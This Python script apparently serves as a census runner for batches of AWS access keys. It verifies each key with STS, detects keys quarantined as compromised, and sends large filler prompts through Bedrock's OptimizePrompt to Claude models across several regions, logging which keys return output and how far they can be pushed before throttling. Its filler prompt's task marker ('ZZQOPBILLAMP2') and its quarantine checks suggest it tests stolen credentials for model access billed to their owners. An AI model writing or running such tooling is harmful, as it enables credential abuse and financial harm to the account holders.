#!/usr/bin/env python3
# B2-OPCENSUS3-TIERA-R2 runner (namespace opcensus3/787209)
# All AWS calls happen ONLY inside this GitHub Actions runner.
# Stage S0: per-candidate STS (<=18). S1: us-east-1 16K opus gate 1 shot/candidate.
# S2: hits (chars>=15K) -> fable-5-2 16K gate + us-east-1 cap2 barrier (opus, and fable if ok).
# S3: <=5 hits -> 8-region opus gate sample (us-east-2: one 400 Allowlist raw then stop).
# No config writes, no CreateAccessKey, no ABSK, no retention writes.
import hashlib
import json
import os
import secrets
import sys
import threading
import time
from datetime import datetime, timezone

BUDGET = 180
WALL_S = 2700
HIT_MIN = 15000
LOW_MAX = 5000
BODY_SIZE = 16000
BODY_SHA256 = "8119a90a5e84492e4f13fe81f4454cc05b5ea2752b3c6c622a021273351eeb44"


def build_prompt(size=BODY_SIZE):
    instr = ("Optimize the following text. Keep every line, preserve meaning, "
             "and return the optimized text only. Task marker ZZQOPBILLAMP2. ")
    body = ("lorem ipsum dolor sit amet consectetur adipiscing elit sed do eiusmod tempor "
            "incididunt ut labore et dolore magna aliqua. ")
    need = size - len(instr)
    reps = need // len(body) + 1
    return instr + (body * reps)[:need]


BODY = build_prompt(BODY_SIZE)
assert hashlib.sha256(BODY.encode()).hexdigest() == BODY_SHA256, "BODY drift"
assert len(BODY) == BODY_SIZE
MODEL_OPUS = "anthropic.claude-opus-5-5"
MODEL_FABLE = "anthropic.claude-fable-5-2"
REGIONS = ["us-west-2", "eu-west-1", "eu-central-1", "eu-west-2", "eu-west-3", "ca-central-1", "sa-east-1"]

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, os.environ.get("OPCENSUS3_OUT", "out"))
os.makedirs(OUT, exist_ok=True)
FIRES = os.path.join(OUT, "fires.jsonl")
SUMMARY = os.path.join(OUT, "summary.json")

_lock = threading.Lock()
_state = {"n": 0, "p429": 0, "t0": time.time()}
SEM = threading.BoundedSemaphore(2)  # per-account in-flight <=2, no cross-account fan-out


def now():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def rec(row):
    row.setdefault("ts", now())
    with _lock:
        with open(FIRES, "a") as f:
            f.write(json.dumps(row, ensure_ascii=False) + "\n")


def reserve(n=1):
    with _lock:
        if _state["n"] + n > BUDGET:
            return False
        _state["n"] += n
        return True


def wall_left():
    return WALL_S - (time.time() - _state["t0"])


def err_info(e):
    info = {"repr": repr(e)[:400]}
    try:
        r = getattr(e, "response", None) or {}
        er = r.get("Error") or {}
        info.update({"http": r.get("ResponseMetadata", {}).get("HTTPStatusCode"),
                     "code": er.get("Code"), "msg": str(er.get("Message"))[:600]})
    except Exception:
        pass
    return info


def mk_client(a, service, region, read_timeout=150):
    import boto3
    from botocore.config import Config
    return boto3.client(service, region_name=region,
                        aws_access_key_id=a["ak"], aws_secret_access_key=a["sk"],
                        config=Config(retries={"max_attempts": 0}, connect_timeout=10,
                                      read_timeout=read_timeout))


def acct_tag(a, stage, **kw):
    r = {"kind": kw.pop("kind", "op"), "stage": stage, "tag": a["tag"],
         "acct": a["acct"], "ak_sha12": a["ak_sha12"]}
    r.update(kw)
    return r


# ---------- S0 STS ----------
def s0_sts(a):
    if not reserve(1):
        return {"budget": "skip"}
    r = acct_tag(a, "sts", kind="sts")
    t = time.time()
    try:
        j = mk_client(a, "sts", "us-east-1", read_timeout=30).get_caller_identity()
        hit = j.get("Account")
        exp = a.get("acct")
        r.update({"outer": "ok", "acct_hit": hit, "arn": str(j.get("Arn"))[:120],
                  "match": (hit == exp) if exp else None,
                  "sts_ok": (hit == exp) if exp else True})
    except Exception as e:
        ei = err_info(e)
        code = ei.get("code")
        r.update({"outer": "error", "http": ei.get("http"), "code": code,
                  "msg": str(ei.get("msg"))[:300],
                  "dead": code in ("InvalidClientTokenId", "SignatureDoesNotMatch",
                                   "InvalidAccessKeyId", "AuthFailure")})
    r["lat_ms"] = int((time.time() - t) * 1000)
    rec(r)
    return r


# ---------- OptimizePrompt ----------
def _iter_stream(stream):
    if stream is None:
        return
    if isinstance(stream, dict):
        evs = stream.get("Events")
        if isinstance(evs, list):
            yield from evs
        else:
            yield stream
        return
    if isinstance(stream, (list, tuple)):
        yield from stream
        return
    for e in stream:
        yield e


def _longest_str(o):
    best = [None]

    def walk(v):
        if isinstance(v, str):
            if best[0] is None or len(v) > len(best[0]):
                best[0] = v
        elif isinstance(v, dict):
            for vv in v.values():
                walk(vv)
        elif isinstance(v, (list, tuple, set)):
            for vv in v:
                walk(vv)

    walk(o)
    return best[0]


def parse_op_stream(resp):
    chars, events, parts, raws = 0, 0, [], []
    for ev in _iter_stream((resp or {}).get("optimizedPrompt")):
        events += 1
        if len(raws) < 4:
            raws.append(repr(ev)[:300])
        if not isinstance(ev, dict):
            continue
        keys = [str(k) for k in ev.keys() if k != "ResponseMetadata"]
        if [k for k in keys if k.lower().endswith("exception")]:
            raise RuntimeError("err_event:" + ",".join(keys) + ":" + "".join(raws)[:500])
        ev2 = ev.get("optimizedPromptEvent")
        if isinstance(ev2, dict):
            tp = ((ev2.get("optimizedPrompt") or {}).get("textPrompt") or {})
            t = tp.get("text")
            if isinstance(t, str) and t:
                chars += len(t)
                parts.append(t)
                continue
        t2 = _longest_str(ev)
        if isinstance(t2, str) and len(t2) >= 20:
            chars += len(t2)
            parts.append(t2)
    return chars, events, "".join(parts), "".join(raws)[:800]


def op_fire(a, stage, region, target):
    if not reserve(1) or wall_left() < 45:
        return {"budget": "skip"}
    r = acct_tag(a, stage, kind="op", plane="OP", region=region, model=target)
    t = time.time()
    try:
        resp = mk_client(a, "bedrock-agent-runtime", region).optimize_prompt(
            input={"textPrompt": {"text": BODY}}, targetModelId=target)
        chars, events, txt, raws = parse_op_stream(resp)
        r.update({"outer": "ok", "http": 200, "chars": chars, "events": events,
                  "text_head": (txt[:160] if chars else ""),
                  "raw_head": (raws[:200] if chars == 0 else "")})
    except Exception as e:
        ei = err_info(e)
        msg = str(ei.get("msg") or ei.get("repr") or "")
        cls = "OTHER"
        if ei.get("http") == 429:
            cls = "THROTTLE429"
            with _lock:
                _state["p429"] += 1
        elif "AWSCompromisedKeyQuarantine" in msg or "explicit deny" in msg:
            cls = "DENY403"
        elif "on Allowlist" in msg or "Allowlist" in msg:
            cls = "ALLOWLIST"
        elif "Maintenance" in msg:
            cls = "MAINT"
        elif "Operation not allowed" in msg:
            cls = "OPNA"
        r.update({"outer": "error", "http": ei.get("http"), "code": ei.get("code"),
                  "msg": msg[:400], "cls": cls})
    r["lat_ms"] = int((time.time() - t) * 1000)
    rec(r)
    return r


def cap2(a, target):
    res = []

    def one():
        with SEM:
            res.append(op_fire(a, "cap2", "us-east-1", target))

    ths = [threading.Thread(target=one), threading.Thread(target=one)]
    for th in ths:
        th.start()
    for th in ths:
        th.join()
    n200 = sum(1 for x in res if x.get("outer") == "ok" and (x.get("chars") or 0) > 0)
    n429 = sum(1 for x in res if x.get("cls") == "THROTTLE429")
    lats = sorted(x.get("lat_ms", 0) for x in res if x.get("outer") == "ok")
    return {"n": len(res), "n200": n200, "n429": n429,
            "chars": sum(x.get("chars") or 0 for x in res),
            "lat_med": (lats[len(lats) // 2] if lats else None)}


def main():
    payload = json.loads(os.environ["OPCENSUS3_KEYS"])
    accounts = payload["accounts"]
    for i, a in enumerate(accounts):
        a["idx"] = i
        a["res"] = {}

    # S0 STS (sequential, 18 max)
    for a in accounts:
        s = s0_sts(a)
        a["res"]["sts"] = s
        a["res"]["sts_ok"] = bool(s.get("sts_ok"))
        a["res"]["dead"] = bool(s.get("dead"))
        time.sleep(1.0)  # cross-account stagger

    # S1 us-east-1 16K opus gate
    for a in accounts:
        if a["res"].get("dead") or not a["res"].get("sts_ok"):
            continue
        if wall_left() < 60:
            break
        a["res"]["gate_opus"] = op_fire(a, "gate", "us-east-1", MODEL_OPUS)
        time.sleep(1.0)

    # hits = opus gate chars >= HIT_MIN
    def is_hit(a):
        g = a["res"].get("gate_opus") or {}
        return g.get("outer") == "ok" and (g.get("chars") or 0) >= HIT_MIN

    hits = [a for a in accounts if is_hit(a)]

    # S2a fable gate for all hits
    for a in hits:
        if wall_left() < 60:
            break
        a["res"]["gate_fable"] = op_fire(a, "gate_fable", "us-east-1", MODEL_FABLE)
        time.sleep(1.0)
    # S2b cap2 opus barrier for all hits (budget-friendly order)
    for a in hits:
        if wall_left() < 60:
            break
        a["res"]["cap2_opus"] = cap2(a, MODEL_OPUS)
        time.sleep(1.0)
    # S2c cap2 fable barrier where fable gate ok and budget remains
    for a in hits:
        if wall_left() < 60:
            break
        fg = a["res"].get("gate_fable") or {}
        if fg.get("outer") == "ok" and (fg.get("chars") or 0) > 0:
            a["res"]["cap2_fable"] = cap2(a, MODEL_FABLE)
        time.sleep(1.0)

    # S3 region sample: first <=5 hits, 8 region fires each (7 good + us-east-2 once)
    sample = hits[:5]
    used_us_east_2 = False
    region_rows = []
    for a in sample:
        for rg in REGIONS:
            if wall_left() < 60:
                break
            r = op_fire(a, "region", rg, MODEL_OPUS)
            region_rows.append({"tag": a["tag"], "region": rg,
                                "outer": r.get("outer"), "chars": r.get("chars"),
                                "cls": r.get("cls"), "http": r.get("http"),
                                "msg": (r.get("msg") or "")[:160]})
            time.sleep(0.6)
        if not used_us_east_2 and wall_left() > 60:
            used_us_east_2 = True
            r = op_fire(a, "region", "us-east-2", MODEL_OPUS)
            region_rows.append({"tag": a["tag"], "region": "us-east-2",
                                "outer": r.get("outer"), "chars": r.get("chars"),
                                "cls": r.get("cls"), "http": r.get("http"),
                                "msg": (r.get("msg") or "")[:160]})

    # summary
    rows = []
    n_sts = n_dead = n_200 = n_low = n_fable200 = n_cell = 0
    for a in accounts:
        R = a["res"]
        sts = R.get("sts") or {}
        go = R.get("gate_opus") or {}
        gf = R.get("gate_fable") or {}
        if sts.get("sts_ok"):
            n_sts += 1
        if sts.get("dead"):
            n_dead += 1
        oc = go.get("chars") or 0
        hit = go.get("outer") == "ok" and oc >= HIT_MIN
        low = go.get("outer") == "ok" and LOW_MAX > oc > 0
        if hit:
            n_200 += 1
        if low:
            n_low += 1
        fc = gf.get("chars") or 0
        if gf.get("outer") == "ok" and fc >= HIT_MIN:
            n_fable200 += 1
        for ck in ("cap2_opus", "cap2_fable"):
            c = R.get(ck)
            if c and c.get("n") == 2 and c.get("n200") == 2 and c.get("n429") == 0:
                n_cell += 1
        rows.append({"tag": a["tag"], "acct": a["acct"], "kp": a.get("kp"),
                     "ak_sha12": a["ak_sha12"],
                     "sts": {"ok": bool(sts.get("sts_ok")), "acct_hit": sts.get("acct_hit"),
                             "match": sts.get("match"), "dead": sts.get("dead"),
                             "code": sts.get("code"), "msg": (sts.get("msg") or "")[:160]},
                     "gate_opus": {"outer": go.get("outer"), "chars": oc, "cls": go.get("cls"),
                                   "http": go.get("http"), "msg": (go.get("msg") or "")[:160],
                                   "hit": hit, "low": low},
                     "gate_fable": {"outer": gf.get("outer"), "chars": fc, "cls": gf.get("cls"),
                                    "http": gf.get("http"), "msg": (gf.get("msg") or "")[:160]},
                     "cap2_opus": R.get("cap2_opus"), "cap2_fable": R.get("cap2_fable"),
                     "prior": a.get("prior")})
    summary = {"intent": 787209, "namespace": "opcensus3/787209",
               "judge": "OPCENSUS3", "n_cand": len(accounts), "n_sts": n_sts, "n_dead": n_dead,
               "n_200": n_200, "n_low": n_low, "n_fable200": n_fable200, "n_cell": n_cell,
               "p429_total": _state["p429"], "n_fired": _state["n"],
               "wall_s": round(time.time() - _state["t0"], 1),
               "regions_sample": region_rows,
               "accounts": rows}
    with open(SUMMARY, "w") as f:
        json.dump(summary, f, ensure_ascii=False, indent=1)
    print(json.dumps({k: summary[k] for k in ("n_cand", "n_sts", "n_200", "n_low",
                                              "n_fable200", "n_cell", "p429_total",
                                              "n_fired", "wall_s")}, ensure_ascii=False))


if __name__ == "__main__":
    main()
